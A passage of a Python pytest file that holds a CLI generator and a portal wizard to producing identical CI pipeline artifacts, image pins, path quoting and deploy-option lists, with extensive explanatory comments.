                pytest.fail(f"{rel}: cannot tokenise {probe!r}: {exc}")
            severed = [
                t for t in tokens
                if first_word in t and _SPACED_SUBDIR not in t
            ]
            assert not severed, (
                f"{rel} (--deploy {deploy}): the shell splits\n  {line}\n"
                f"into {tokens}, severing {severed} from the rest of the path. "
                "The offset-derived path needs quoting at this site."
            )


@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_a_spaced_offset_survives_precommit_shlex(
    generated_spaced, deploy
) -> None:
    """⛔ pre-commit tokenises `entry` with shlex and execs WITHOUT a shell.

    So the quoting has to survive shlex specifically, and the value it yields
    has to be the whole directory — this is the artifact whose filter the old
    subdirectory remedy forgot entirely, so it gets its own assertion rather
    than riding on the shell one.
    """
    target = generated_spaced[deploy]
    doc = yaml.safe_load(
        (target / ".pre-commit-config.da.yaml").read_text(encoding="utf-8"))
    hooks = [h for entry in doc["repos"] for h in entry["hooks"]]
    assert hooks, "the generated pre-commit snippet declares no hook"
    want = f"{_init_precommit._PRECOMMIT_REPO_MOUNT}/{_SPACED_SUBDIR}/conf.d"
    for hook in hooks:
        tokens = shlex.split(hook["entry"])
        idx = tokens.index("--config-dir")
        assert tokens[idx + 1] == want, (
            f"hook {hook['id']!r}: shlex reads `--config-dir` as "
            f"{tokens[idx + 1]!r}, not {want!r}. An unquoted space here points "
            "the hook at a directory that does not exist, and pre-commit "
            "reports nothing."
        )


@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_a_spaced_offset_stays_one_value_in_every_yaml_face(
    generated_spaced, deploy
) -> None:
    """⚠️ The other half of the same question, and its answer is different.

    The YAML faces — `on.paths`, `rules:changes`, `rules:exists`, `CONFIG_DIR`
    — are read by GitHub and GitLab, not by a shell, so a space needs no
    escaping there and quoting one would be cargo cult. Pinned so a future
    "fix" does not add quotes that end up inside the matched value.
    """
    target = generated_spaced[deploy]
    workflow = load_workflow(target / _GH_WORKFLOW)
    pipeline = yaml.safe_load((target / _GL_PIPELINE).read_text(encoding="utf-8"))
    values = (
        _gh_trigger_paths(workflow)
        + _gl_change_paths(pipeline)
        + [workflow["env"]["CONFIG_DIR"], pipeline["variables"]["CONFIG_DIR"]]
    )
    assert values, "no YAML-face value carried the offset"
    for value in values:
        assert isinstance(value, str) and value.startswith(
            f"{_SPACED_SUBDIR}/"), (
            f"--deploy {deploy}: {value!r} did not come back as one scalar "
            f"starting with {_SPACED_SUBDIR!r}/."
        )
        assert '"' not in value and "'" not in value, (
            f"--deploy {deploy}: {value!r} carries a quote character. These "
            "faces are matched literally, so a quote becomes part of the path "
            "and the filter stops matching."
        )


# ============================================================
# ── 6. ONE image pin across BOTH customer-CI generators (#1351) ──
# ============================================================
#
# #1351's divergence table has a "da-tools 映像" row: the CLI takes the image
# from `--da-tools-image` (default `DA_TOOLS_IMAGE`) while the hand-kept wizard
# had it typed into four template literals. That row is now closed on the
# wizard side; this section is the gate that keeps it closed, because the two
# legs are separate programs in separate languages and nothing else compares
# them.
#
# ⛔ Both sides are READ BY EXECUTION, not by parsing source: `_init_pins.DA_TOOLS_IMAGE`
# is the real module attribute and the portal value comes from evaluating the
# real ESM module under node (`_call_portal`). A regex over either source would
# be a third hand-kept copy of the thing under test — the defect, wearing the
# costume of the guard. The one anchor check that IS textual exists only so a
# renamed export dies with a sentence instead of a node stack trace.
#
# Two probe images rather than one, and BOTH floating (`:latest`):
#   * non-default on both sides, so the CLI's flag handling (and the wizard's
#     `--da-tools-image` flag, which it now emits for every image, the default
#     included) is exercised identically in both runs, which is what makes the
#     A→B substitution an exact equality;
#   * both floating, so the wizard's floating-tag note renders in both and does
#     not itself become a difference;
#   * `.invalid` is RFC 2606's reserved TLD — nothing resolves, nothing is
#     pulled, and a probe that escaped into a real artifact fails loudly rather
#     than quietly pointing at someone's registry.
_SENTINEL_IMAGE_A = "registry.invalid/da-tools-probe-a:latest"
_SENTINEL_IMAGE_B = "registry.invalid/da-tools-probe-b:latest"

# The wizard's three customer-facing artifacts. `cicdGeneratedPaths` /
# `cicdGenerateFileTree` are deliberately absent: they answer "which files",
# not "which image", and section 5 already holds them to `run_init`.
_PORTAL_IMAGE_BEARING_GENERATORS = (
    "cicdGenerateInitCommand",
    "cicdGenerateDockerCommand",
    "cicdGenerateGitHubActionsPreview",
)


def _cli_default_image() -> str:
    """The image a customer gets from `da-tools init` with no flag.

    ⛔ Read off the PARSER, not off ``DA_TOOLS_IMAGE``. The constant is the
    intended single source, but what reaches the customer is whatever argparse
    applies; `default="…"` written as its own literal would leave the constant
    untouched, keep `test_the_cli_spells_the_da_tools_image_exactly_once` at a
    count of one, and change the default under every check that reads the
    constant. So take the effective value, then hold the constant to it.
    """
    defaults = [a.default for a in ip._build_parser()._actions
                if a.dest == "da_tools_image"]
    assert defaults, (
        "the init parser no longer declares --da-tools-image; re-point this "
        "gate at whatever now carries the customer-facing default"
    )
    assert defaults[0] == _init_pins.DA_TOOLS_IMAGE, (
        f"`--da-tools-image` defaults to {defaults[0]!r} while DA_TOOLS_IMAGE "
        f"is {_init_pins.DA_TOOLS_IMAGE!r}. Everything else in this repo that asks "
        f"'what is the default image' reads the constant, so the two must not "
        f"differ: the flag's default is what customers actually get."
    )
    return defaults[0]


@_needs_node
def test_both_customer_ci_generators_default_to_the_same_image(tmp_path) -> None:
    """The gate itself: one default, two programs.

    A customer reaches `da-tools init` through the CLI or through the portal
    wizard. Which one they used must not decide which image their pipeline
    pulls.
    """
    src = _PORTAL_GENERATORS.read_text(encoding="utf-8")
    assert "cicdDaToolsImage" in src and "CICD_DEFAULT_DA_TOOLS_IMAGE" in src, (
        "the portal wizard no longer exports `cicdDaToolsImage` / "
        "`CICD_DEFAULT_DA_TOOLS_IMAGE`, so this gate can no longer read the "
        "value it exists to compare. Re-point it at wherever the wizard now "
        "gets its default image; do NOT delete the check, which is the only "
        "thing standing between a moved default and a gate that grades "
        "nothing."
    )
    cli_default = _cli_default_image()
    portal_default = _call_portal(tmp_path, "cicdDaToolsImage", {})
    assert portal_default == cli_default, (
        f"the two generators that write customer CI disagree on the default "
        f"da-tools image:\n"
        f"  CLI    (scripts/tools/ops/init_project.py, the effective "
        f"--da-tools-image default): {cli_default}\n"
        f"  portal (cicd-setup-wizard/utils/generators.js "
        f"CICD_DEFAULT_DA_TOOLS_IMAGE): {portal_default}\n"
        f"Whichever is right, both must say it — a customer does not know "
        f"which of the two produced the pipeline they are running."
    )


@_needs_node
@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_no_portal_generator_keeps_its_own_copy_of_the_image(tmp_path, deploy) -> None:
    """Stops the gate above from grading a decorative constant.

    The constant can be correct while a generator still has the reference typed
    into its template literal — which is the state #1351 recorded, and the
    state a partial fix leaves behind.
    """
    base = {"ci": "github", "deploy": deploy,
            "tenants": ["db-a"], "packs": ["mariadb"]}
    for fn in _PORTAL_IMAGE_BEARING_GENERATORS:
        a = _call_portal(tmp_path, fn, {**base, "daToolsImage": _SENTINEL_IMAGE_A})
        b = _call_portal(tmp_path, fn, {**base, "daToolsImage": _SENTINEL_IMAGE_B})
        assert _SENTINEL_IMAGE_A in a, (
            f"{fn} (deploy={deploy}) named the configured image nowhere in its "
            f"output, so the two assertions below would pass on a generator "
            f"that ignores the setting entirely:\n{a}"
        )
        assert _init_pins.DA_TOOLS_IMAGE not in a, (
            f"{fn} (deploy={deploy}) still emits {_init_pins.DA_TOOLS_IMAGE} while the "
            f"customer configured {_SENTINEL_IMAGE_A} — a hand-kept copy of "
            f"the default survives in this generator:\n{a}"
        )
        assert a.replace(_SENTINEL_IMAGE_A, _SENTINEL_IMAGE_B) == b, (
            f"{fn} (deploy={deploy}) changed by more than the image when only "
            f"the image changed, or by less than the image where it should "
            f"have. Substituting probe A for probe B in the first output does "
            f"not reproduce the second."
        )


@pytest.mark.parametrize("ci", CI_CHOICES)
def test_no_file_da_tools_init_writes_keeps_its_own_copy_of_the_image(
        tmp_path, ci) -> None:
    """The CLI half of the same question, asked of the files on disk.

    ⛔ Asked of `run_init`, not of the generator functions: `_gen_github_actions`
    taking the image faithfully says nothing about `.pre-commit-config.da.yaml`,
    which used to hardcode it (#1337 ④) and runs on every developer laptop.
    """
    def _write(image: str, sub: str) -> dict[Path, str]:
        target = tmp_path / sub
        _init_generate.run_init(
            {
                "ci": ci,
                "deploy": "kustomize",
                "rule_packs": ["mariadb"],
                "tenants": ["db-a"],
                "namespace": "monitoring",
                "da_tools_image": image,
            },
            str(target),
        )
        return {p.relative_to(target): p.read_text(encoding="utf-8")
                for p in sorted(target.rglob("*")) if p.is_file()}

    a = _write(_SENTINEL_IMAGE_A, f"{ci}-probe-a")
    b = _write(_SENTINEL_IMAGE_B, f"{ci}-probe-b")

    for rel, text in sorted(a.items()):
        assert _init_pins.DA_TOOLS_IMAGE not in text, (
            f"`da-tools init --ci {ci} --da-tools-image {_SENTINEL_IMAGE_A}` "
            f"still wrote {_init_pins.DA_TOOLS_IMAGE} into {rel} — the flag is "
            f"silently ignored on that artifact."
        )

    carriers = sorted(rel for rel, text in a.items() if _SENTINEL_IMAGE_A in text)
    assert carriers, (
        f"no file written for --ci {ci} names the da-tools image at all, so "
        f"the loop above passed without reading a single image reference. "
        f"Either run_init stopped emitting the tool image (a customer pipeline "
        f"with no tool in it) or this test is initialising the wrong thing."
    )
    # ⛔ Named, not merely counted: `--ci github` MUST put the tool image in the
    # workflow it writes. That is the artifact #1351 is about, and "some file
    # somewhere mentioned it" would stay green if it moved out of the pipeline.
    if ci in ("github", "both"):
        assert Path(".github/workflows/dynamic-alerting.yaml") in carriers, carriers
    if ci in ("gitlab", "both"):
        assert Path(".gitlab-ci.d/dynamic-alerting.yml") in carriers, carriers

    for rel in carriers:
        assert a[rel].replace(_SENTINEL_IMAGE_A, _SENTINEL_IMAGE_B) == b[rel], (
            f"{rel} differs between the two probe runs by more than the image "
            f"itself — substituting probe A for probe B does not reproduce the "
            f"second run's file."
        )


def test_the_cli_help_for_da_tools_image_states_the_real_default() -> None:
    """`--help` is the third place the default is written down, in prose.

    The constant's own comment says "A CONSTANT, not two literals", recording
    that this exact split (defaults dict + argparse default) had already been
    fixed once. The help text is the copy that survived: it spelled the ref out
    per language, so a bump moved the value and left `--help` telling the
    customer something that was no longer true.

    ⛔ Since #2900 the default is derived from VERSION, so no help literal CAN
    name it: each language's entry carries a `{default}` slot, and the help the
    parser actually renders must contain the real default. Both halves are
    checked — the slot in every language (the other language is not rendered
    in this process), and the rendered string in this one.
    """
    entry = ip._HELP["da_tools_image"]
    assert entry, "the --da-tools-image help entry vanished; re-point this check"
    for lang, text in sorted(entry.items()):
        assert "{default}" in text, (
            f"`--da-tools-image` help ({lang}) has no {{default}} slot, so it "
            f"cannot name the actual default {_init_pins.DA_TOOLS_IMAGE}:\n  {text}")
    rendered = [a.help for a in ip._build_parser()._actions
                if a.dest == "da_tools_image"]
    assert rendered and _init_pins.DA_TOOLS_IMAGE and _init_pins.DA_TOOLS_IMAGE in rendered[0], (
        f"rendered `--da-tools-image` help does not name the actual default "
        f"{_init_pins.DA_TOOLS_IMAGE}: {rendered}")


def test_the_cli_spells_the_da_tools_image_exactly_once() -> None:
    """One spelling, so `--da-tools-image` cannot be honoured in only some places.

    ⛔ #2900 changed WHAT is spelled once. The default used to be a literal
    (`…:latest`); it is now `<repository>:v<VERSION>`, derived. So the check is
    twofold: no string constant equals the full default ref (a second, frozen
    copy of the tag — the shape that would keep shipping one release after a
    bump), and the repository itself is spelled as a constant exactly once —
    the `_DA_TOOLS_REPOSITORY` assignment. Docstrings and help sentences merely
    CONTAIN the repository and do not register.
    """
    # The tool is init_project.py plus its `_init_*` siblings.
    consts = [(f.name, n) for f in (_INIT_PROJECT,
                                    *sorted(_INIT_PROJECT.parent.glob("_init_*.py")))
              for n in ast.walk(parse_py(f))
              if isinstance(n, ast.Constant) and isinstance(n.value, str)]
    frozen = [f"{f}:{n.lineno}" for f, n in consts
              if n.value == _init_pins.DA_TOOLS_IMAGE]
    assert not frozen, (
        f"{_init_pins.DA_TOOLS_IMAGE} is spelled as a literal at {frozen}; the "
        f"default is derived from VERSION and a literal copy freezes it at one "
        f"release.")
    repo = [f"{f}:{n.lineno}" for f, n in consts
            if n.value == _init_pins._DA_TOOLS_REPOSITORY]
    assert len(repo) == 1, (
        f"{_init_pins._DA_TOOLS_REPOSITORY} is spelled as a string constant "
        f"{len(repo)} time(s) in init_project.py and _init_*.py ({repo}); it "
        f"must be exactly one — the _DA_TOOLS_REPOSITORY assignment.")
    assert _init_pins.DA_TOOLS_IMAGE.startswith(_init_pins._DA_TOOLS_REPOSITORY + ":v"), (
        _init_pins.DA_TOOLS_IMAGE)


# ============================================================
# ── 7. The two generators held to EACH OTHER: the whole file (#1351) ──
# ============================================================
#
# owner ruling (a) on #1351 (2026-09-25): the wizard's GitHub preview is the
# complete, paste-ready file `da-tools init --ci github` writes. So the gate is
# no longer a set of axes — job set, top-level keys, trigger trees, step
# NAMES, apply flags, apply runtime — each with its own declared exception
# (`env:` and `name:` at the top level, step BODIES out of scope). It is the
# file itself: the preview must EQUAL `run_init()`'s output, byte for byte,
# comments included.
#
# ⛔ Why bytes and not parsed YAML. The last divergence this ticket measured
# before the ruling was inside a `run:` body — the preview's blast-radius step
# had no "conf.d does not exist in this commit" refusal, so a moved config
# directory produced a report saying "no changes" on every run — and a
# comparison that ignores bodies (as the old step-name gate did) cannot see
# that. Parsed-YAML equality would see bodies but not the YAML comments the
# customer reads as documentation of their own pipeline, and those drift the
# same way: two hand-kept copies, each edited one at a time.
#
# ⚠️ ONE line is the wizard's own and is removed before comparing: the
# floating-tag note (`… can be repointed at different code …`). It is a
# function of the image the customer typed, which the CLI does not judge, and
# it is a YAML comment on its own line directly above `jobs:`. The removal is
# exact, not a filter: that line must appear at most once, at that position,
# and must appear for a mutable reference — otherwise "removed the note" could
# silently mean "removed nothing" or "removed something else".
#
# The GitLab leg has no YAML preview in the wizard — only the root shell's
# `include:` snippet, shown as a literal in the JSX — so its comparison is the
# include test at the end of this section.
#
# ⚠️ What this does NOT buy: it does not make the generators one. The preview
# is still a transcription (#1351 待辦 1 decided against one template); this
# is the gate that makes any drift between the two a red test instead of a
# quiet difference.

_PIN_NOTE_MARKER = "can be repointed at different code without this file changing"


def _without_pin_note(preview: str, *, expect_note: bool) -> str:
    """Drop the wizard's floating-tag note — exactly that line, or fail."""
    lines = preview.split("\n")
    hits = [i for i, line in enumerate(lines) if _PIN_NOTE_MARKER in line]
    if not expect_note:
        assert hits == [], (
            f"the preview carries a floating-tag note for an image it should "
            f"call immutable: {[lines[i] for i in hits]}"
        )
        return preview
    assert len(hits) == 1, (
        f"expected exactly one floating-tag note line in the preview, found "
        f"{len(hits)}; removing 'the note' is only well-defined for one"
    )
    i = hits[0]
    assert lines[i].startswith("# "), f"the note is not a YAML comment: {lines[i]!r}"
    assert i + 1 < len(lines) and lines[i + 1] == "jobs:", (
        f"the note must sit directly above `jobs:`, found it above "
        f"{lines[i + 1] if i + 1 < len(lines) else '<end of file>'!r}"
    )
    return "\n".join(lines[:i] + lines[i + 1:])


def _assert_same_file(cli_text: str, preview: str, label: str) -> None:
    assert cli_text.strip(), f"the CLI wrote an empty workflow ({label})"
    if preview == cli_text:
        return
    diff = "".join(difflib.unified_diff(
        cli_text.splitlines(keepends=True), preview.splitlines(keepends=True),
        fromfile="da-tools init (scripts/tools/ops/init_project.py)",
        tofile="wizard preview (cicd-setup-wizard/utils/generators.js)", n=2))
    pytest.fail(
        f"the wizard's GitHub preview is not the file `da-tools init` writes "
        f"({label}):\n{diff[:6000]}\n"
        f"⛔ The preview is labelled `.github/workflows/dynamic-alerting.yaml` "
        f"and is the file the customer pastes (#1351 ruling (a)). Update "
        f"cicdGenerateGitHubActionsPreview from a fresh run_init() render — "
        f"do not loosen this comparison."
    )


@_needs_node
@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_the_wizard_preview_is_the_file_init_writes(
        generated, tmp_path, deploy) -> None:
    """Default settings: the preview, minus its one note line, IS the artifact."""
    cli_text = (generated[("github", deploy)] / _GH_WORKFLOW).read_text(
        encoding="utf-8")
    preview = _load_portal_preview(tmp_path, deploy)
    _assert_same_file(
        cli_text,
        # #2900: the default is OUR repository at a release tag, which the
        # wizard (like the CLI) treats as immutable, so the note must be absent
        # — its presence would tell the customer their pin floats.
        _without_pin_note(preview, expect_note=False),
        f"deploy={deploy}, default image",
    )


# Two images the wizard's own tests treat as the boundary of its note: a foreign
# version tag (mutable — a registry we cannot speak for) and a digest (the one
# reference that cannot be repointed).
_CUSTOM_IMAGES = [
    ("registry.internal/da-tools:v1", True),
    ("registry.internal/da-tools@sha256:" + "0" * 64, False),
]


@_needs_node
@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
@pytest.mark.parametrize(("image", "mutable"), _CUSTOM_IMAGES)
def test_a_custom_image_reaches_both_files_the_same_way(
        tmp_path, deploy, image, mutable) -> None:
    """`--da-tools-image X` and the wizard's image field must write one file.

    ⛔ Not redundant with the default case. At the default both legs could be
    spelling the same literal independently; a custom value is what proves the
    preview threads the wizard's field to the same ONE place (`env:
    DA_TOOLS_IMAGE`) that the CLI threads its flag to.
    """
    target = tmp_path / "init"
    target.mkdir()
    _init_generate.run_init(
        {
            "ci": "github",
            "deploy": deploy,
            "rule_packs": ["mariadb"],
            "tenants": ["tenant-x"],
            "namespace": "monitoring",
            "da_tools_image": image,
        },
        str(target),
    )
    cli_text = (target / _GH_WORKFLOW).read_text(encoding="utf-8")
    assert f"DA_TOOLS_IMAGE: {image}\n" in cli_text, (
        "the CLI did not write the requested image into its env block, so the "
        "comparison below would not be about the image at all"
    )
    preview = _call_portal(
        tmp_path,
        "cicdGenerateGitHubActionsPreview",
        {"deploy": deploy, "tenants": [], "packs": [], "daToolsImage": image},
    )
    _assert_same_file(
        cli_text,
        _without_pin_note(preview, expect_note=mutable),
        f"deploy={deploy}, image={image}",
    )


# ⛔ ONE literal path string, for the reason stated at the top of this file:
# verify_diff builds its source→test map by scanning for exactly these.
_PORTAL_WIZARD_JSX = (
    _REPO_ROOT
    / "tools/portal/src/interactive/tools/cicd-setup-wizard.jsx"
)

# The wizard has no GitLab YAML preview; it shows the ROOT SHELL's include block
# as a literal in the JSX instead (#1351: "GitLab 那腿有一個無守衛的手抄"). The
# existing guard next door checks that what we show a customer is valid YAML —
# it cannot see that the path inside it is the path `init` writes. Measured on
# `6ed6f40e`: changing the literal to a wrong path left this file's 317 tests
# green.
_JSX_INCLUDE_RE = re.compile(r"'(include:(?:\\n|[^']){2,}?)'")


def test_the_wizard_include_snippet_names_the_pipeline_the_cli_writes(
        generated) -> None:
    """The pasted include must name the file `da-tools init` actually wrote."""
    assert _PORTAL_WIZARD_JSX.is_file(), f"missing {_PORTAL_WIZARD_JSX}"
    src = _PORTAL_WIZARD_JSX.read_text(encoding="utf-8")

    found = _JSX_INCLUDE_RE.findall(src)
    assert len(found) == 1, (
        f"expected exactly one `include:` snippet literal in "
        f"{_PORTAL_WIZARD_JSX.name}, found {len(found)}: {found}. ⛔ Zero means "
        f"this test now grades nothing — re-point it at wherever the wizard "
        f"shows the block, do not delete it. More than one means two snippets "
        f"are shown and only one is being held to the artifact."
    )
    # A JS single-quoted literal: the only escape used here is \n.
    snippet = found[0].replace("\\n", "\n")
    shown = yaml.safe_load(snippet)
    assert isinstance(shown, dict) and shown.get("include"), (
        f"the snippet the wizard shows does not parse to an `include:` "
        f"mapping: {snippet!r}"
    )

    # The artifact side: what `init` put in the root shell it writes.
    root_shell = yaml.safe_load(
        (generated[("gitlab", "kustomize")] / _GL_ROOT_SHELL).read_text(
            encoding="utf-8"))
    assert root_shell.get("include"), (
        "the generated root .gitlab-ci.yml has no `include:` — the comparison "
        "below would grade an empty list"
    )

    assert shown["include"] == root_shell["include"], (
        f"the wizard tells the customer to paste a different include than "
        f"`da-tools init` writes:\n"
        f"  wizard   (cicd-setup-wizard.jsx): {shown['include']}\n"
        f"  artifact ({_GL_ROOT_SHELL.as_posix()}): {root_shell['include']}\n"
        f"GitLab auto-loads the repository-root pipeline and nothing else, so "
        f"a wrong `local:` here is a pipeline that silently never runs — the "
        f"#1357 failure, reintroduced through the wizard."
    )


# ============================================================
# ── 10. The wizard's OPTION LIST vs the CLI's `choices` (#1351) ──
# ============================================================
#
# ⛔ Nothing compared these two before, and retiring `--deploy argocd` is what
# made that measurable: the flag had to be removed from the parser AND from
# `CICD_DEPLOY_OPTIONS` in the wizard's fixtures, by hand, in two files, with no
# mechanism tying them together. Had only one been done, the outcome is not a
# crash — it is a wizard that walks a customer through choosing a deploy method,
# renders a command for it, and hands them a `da-tools init` line the CLI
# rejects with `invalid choice`. The reverse (a method the CLI accepts but the
# wizard never offers) is quieter still: nobody finds it.
#
# ⚠️ This is the option LIST, not the generated YAML. Section 7 compares what the
# two generators PRODUCE for a given method; this asks whether they agree on
# which methods exist at all — the axis above every assertion in section 7,
# because a method missing from both lists produces no cells and pytest reports
# an empty parametrize as a pass.

_PORTAL_WIZARD_FIXTURES = (
    _REPO_ROOT
    / "tools/portal/src/interactive/tools/cicd-setup-wizard/fixtures/wizard-defaults.js"
)


def _wizard_option_ids(tmp_path: Path, name: str) -> list[str]:
    """The `id` of each option the wizard offers, read by EVALUATING the module.

    ⛔ Evaluated, not regex-scraped. A regex over `{ id: '…' }` cannot tell an
    option that ships from one inside a comment or a commented-out block, and
    "the list shrank because the line is now a comment" is exactly the edit this
    guard has to catch.

    The module reads `window.__t` at import time (with a fallback), so the driver
    shims a `window` before importing — the portal runs in a browser, and the
    fallback is what makes the shim enough.
    """
    assert _PORTAL_WIZARD_FIXTURES.is_file(), f"missing {_PORTAL_WIZARD_FIXTURES}"
    stripped = _FRONTMATTER_RE.sub(
        lambda m: "\n" * m.group(0).count("\n"),
        _PORTAL_WIZARD_FIXTURES.read_text(encoding="utf-8"),
        count=1,
    )
    module = tmp_path / "wizard-defaults.mjs"
    module.write_text(stripped, encoding="utf-8")
    driver = (
        "globalThis.window = globalThis.window || {};\n"
        f"const m = await import({json.dumps(module.as_uri())});\n"
        f"process.stdout.write(JSON.stringify(m.{name}.map((o) => o.id)));\n"
    )
    proc = _run([_NODE, "--input-type=module", "-e", driver])
    assert proc.returncode == 0, (
        f"could not evaluate {name} from the wizard fixtures:\n"
        f"{proc.stdout}\n{proc.stderr}"
    )
    ids = json.loads(proc.stdout)
    assert isinstance(ids, list) and ids, f"{name} evaluated to {ids!r}"
    return ids


@_needs_node
def test_the_wizard_offers_exactly_the_deploy_methods_the_cli_accepts(tmp_path) -> None:
    """One list of deploy methods, two programs that must agree on it."""
    cli = sorted(ip._parser_choices("--deploy"))
    wizard = sorted(_wizard_option_ids(tmp_path, "CICD_DEPLOY_OPTIONS"))
    assert wizard == cli, (
        f"the wizard and the CLI disagree on which deploy methods exist:\n"
        f"  CLI    (--deploy choices): {cli}\n"
        f"  wizard (CICD_DEPLOY_OPTIONS): {wizard}\n"
        f"  offered but not accepted: {sorted(set(wizard) - set(cli))}\n"
        f"  accepted but not offered: {sorted(set(cli) - set(wizard))}\n"
        f"⛔ The first list is a customer being walked through a choice whose "
        f"`da-tools init` line the CLI then refuses with `invalid choice`; the "
        f"second is a method nobody can reach from the UI. Retiring "
        f"`--deploy argocd` (#1351) needed both files edited by hand, which is "
        f"why this comparison exists."
    )


@_needs_node
def test_the_wizard_offers_exactly_the_ci_platforms_the_cli_accepts(tmp_path) -> None:
    """The same question on the other axis, and it is not redundant.

    The two lists are independent literals: `--ci` could gain a platform while
    `CICD_CI_OPTIONS` does not, and the deploy-method test above would stay
    green. Asked here because the fix for one axis is not the fix for the other.
    """
    cli = sorted(ip._parser_choices("--ci"))
    wizard = sorted(_wizard_option_ids(tmp_path, "CICD_CI_OPTIONS"))
    assert wizard == cli, (
        f"the wizard and the CLI disagree on which CI platforms exist:\n"
        f"  CLI    (--ci choices): {cli}\n"
        f"  wizard (CICD_CI_OPTIONS): {wizard}"
    )


# Fingerprints of the RETIRED MODE, not of Argo CD. Each one can only come from
# the deleted `--deploy argocd` branch: the flag value, the marker field
# `run_init` writes, the sync command that branch ran, the GitLab variable that
# carried its image, and the registry path of the pin itself. ⛔ A bare `argocd`
# is deliberately NOT in here — see this test's docstring for the sentence that
# taught us the difference.
_RETIRED_MODE_MARKERS = (
    "--deploy argocd",
    "deploy_method: argocd",
    "argocd app sync",
    "da_argocd_image",
    "quay.io/argoproj",
)


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_no_generated_file_mentions_the_retired_deploy_method(
        generated, ci, deploy) -> None:
    """#1351: the removal has to reach the ARTIFACTS, not just the flag.

    ⛔ The `--deploy argocd` branch is gone from the parser, so no combination in
    the matrix can select it — which means this test cannot fail by rendering the
    retired stage. What it CAN catch is the residue: a comment, a next-steps
    line, a pinned image or a `MONITORING_NS`-style special case that still names
    argocd and now ships to a customer describing a mode they cannot choose.
    Measured before the removal: the string appeared in the workflow of every
    argocd combination and nowhere else, so a hit here is new residue.

    ⛔ The predicate asks about the MODE, not the word — and the first version of
    this test got that wrong, which is worth keeping on the record. Scanning for
    `"argocd" in line.lower()` red three combinations on a sentence in the
    generated `kustomize/base/README.md` that is both true and useful: "some
    ArgoCD setups need `kustomize.buildOptions` configured cluster-side". Argo CD
    remains a supported deployment ENVIRONMENT; what was retired is a
    `--deploy` value. A guard that cannot tell those apart would push us to
    delete a correct sentence to clear a red.

    ⚠️ Scope: the files this tool WRITES. The docs still describe pointing your
    own Application at the kustomize tree — that is prose we maintain, not an
    artifact we generate.
    """
    root = generated[(ci, deploy)]
    offenders = {}
    for path in sorted(root.rglob("*")):
        if not path.is_file():
            continue
        text = path.read_text(encoding="utf-8", errors="replace")
        hits = [ln.strip() for ln in text.splitlines()
                if any(m in ln.lower() for m in _RETIRED_MODE_MARKERS)]
        if hits:
            offenders[path.relative_to(root).as_posix()] = hits[:3]
    assert not offenders, (
        f"--ci {ci} --deploy {deploy} wrote file(s) naming the retired "
        f"`--deploy argocd` mode: {offenders}\n"
        f"A customer reading their own repo would find a deploy method this "
        f"tool cannot produce. Remove the residue, or if a sentence is really "
        f"about Argo CD as an ENVIRONMENT, put it in the docs — not in a "
        f"generated file."
    )


# The portal describes the wizard in PROSE as well as offering it: a tool card on
# the former onboarding page enumerated the deploy modes the wizard lets you pick.
# ⛔ That sentence went stale when `--deploy argocd` was retired and NOTHING saw
# it — the option-list gate above reads the option data, the artifact gates read
# generated files, and a hand-written "(Kustomize / Helm / ArgoCD)" is neither.
# It was found by grep, which is the definition of a claim with no mechanism.
#
# ⚠️ HONEST SCOPE, because the alternative is a guard that looks wider than it is:
# this sees an ENUMERATION — two or more mode names joined by `/` or `、` on one
# line, where at least one of them is a real deploy method. A sentence that names
# a single method ("…deploys with Helm…"), or one that describes them in running
# prose without a separator, is invisible to it. It is the shape that rotted, not
# every shape that could.
_PORTAL_SRC = _REPO_ROOT / "tools/portal/src"

# Mode names that may appear in such an enumeration. Anything here that is NOT a
# current `--deploy` choice is what the test is looking for. ⛔ Includes retired
# and never-supported names on purpose: the list is "words a reader would take as
# an offered deploy mode", so a Flux row added to this list before Flux is
# supported would red the same way argocd does.
_DEPLOY_WORDS_IN_PROSE = ("kustomize", "helm", "argocd", "argo cd", "flux")

_ENUMERATION_RE = re.compile(
    r"[A-Za-z][A-Za-z ]{1,10}(?:\s*[/、]\s*[A-Za-z][A-Za-z ]{1,10}){1,3}")


def test_no_portal_prose_offers_a_deploy_mode_the_cli_does_not(tmp_path) -> None:
    """A tool card that lists a retired mode is a promise no code keeps."""
    del tmp_path
    assert _PORTAL_SRC.is_dir(), f"missing {_PORTAL_SRC}"
    accepted = {c.lower() for c in ip._parser_choices("--deploy")}
    assert accepted, "read no --deploy choices off the parser"

    offenders: dict[str, list[str]] = {}
    scanned = 0
    for path in sorted(_PORTAL_SRC.rglob("*")):
        if path.suffix not in (".js", ".jsx"):
            continue
        scanned += 1
        for line in path.read_text(encoding="utf-8").splitlines():
            for run in _ENUMERATION_RE.findall(line):
                words = [w.strip().lower() for w in re.split(r"[/、]", run)]
                named = [w for w in words if w in _DEPLOY_WORDS_IN_PROSE]
                stale = [w for w in named if w not in accepted]
                # ⛔ The discriminator, and it took two tries to find. "At least
                # two mode names" is not enough: `GitOps（ArgoCD / Flux）` in
                # a former architecture quiz satisfied it and is about deployment
                # ENVIRONMENTS, which is both true and none of this test's
                # business — the first version red on it, which would have
                # pressured someone to delete a correct sentence. An enumeration
                # of OUR deploy modes contains at least one mode we actually
                # offer; one made only of names we do not offer is about someone
                # else's tooling.
                # ⚠️ Cost of that line, stated rather than hidden: a stale
                # enumeration naming ONLY unaccepted modes is invisible here.
                if not stale or not any(w in accepted for w in named):
                    continue
                if stale:
                    offenders.setdefault(
                        path.relative_to(_REPO_ROOT).as_posix(), []
                    ).append(f"{run.strip()}  (stale: {stale})")

    assert scanned >= 10, (
        f"only {scanned} portal source files scanned — the walk broke, and this "
        f"test would pass over nothing"
    )
    assert not offenders, (
        f"portal prose offers deploy mode(s) the CLI does not accept "
        f"({sorted(accepted)}):\n"
        + "\n".join(f"  {f}: {hits}" for f, hits in sorted(offenders.items()))
        + "\n⛔ A customer reads this as a choice the wizard will give them, then "
        "either never finds it or gets `invalid choice` from the command it "
        "hands them. #1351 retired `--deploy argocd` and left exactly one of "
        "these behind, which is why this test exists."
    )


# ============================================================
# ── 11. Delivered ACTION PINS vs the platform's own (#1417) ──
# ============================================================
#
# ⛔ The half a pin cannot buy. Every `uses:` in the delivered workflow is
# transcribed twice — once in each generator — and `_cli_gh_uses` above pins the
# set. That catches somebody MOVING a pin. It cannot catch the pin that should
# have moved and did not, because the transcription is itself the thing that
